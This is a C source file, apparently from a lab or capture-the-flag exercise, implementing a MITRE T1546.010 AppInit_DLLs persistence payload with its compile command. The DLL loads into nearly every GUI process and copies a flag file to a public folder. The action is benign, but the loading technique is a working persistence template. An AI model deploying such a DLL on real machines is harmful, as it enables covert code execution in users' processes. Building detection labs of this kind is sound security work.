/*
 * T1546.010 – AppInit_DLLs Payload
 * Loaded by ALL user-mode processes that load User32.dll (nearly every GUI app).
 * Compile (MinGW): x86_64-w64-mingw32-gcc -shared -o appinit_payload.dll appinit_payload.c -luser32
 */
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    if (reason == DLL_PROCESS_ATTACH) {
        /* Only act once per boot to avoid spam */
        HANDLE hFile = CreateFileA("C:\\Users\\Public\\appinit_fired.lock",
            GENERIC_WRITE, 0, NULL, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            CopyFileA("C:\\Windows\\System32\\flag_T1546_010.txt",
                      "C:\\Users\\Public\\flag.txt", FALSE);
            CloseHandle(hFile);
        }
    }
    return TRUE;
}
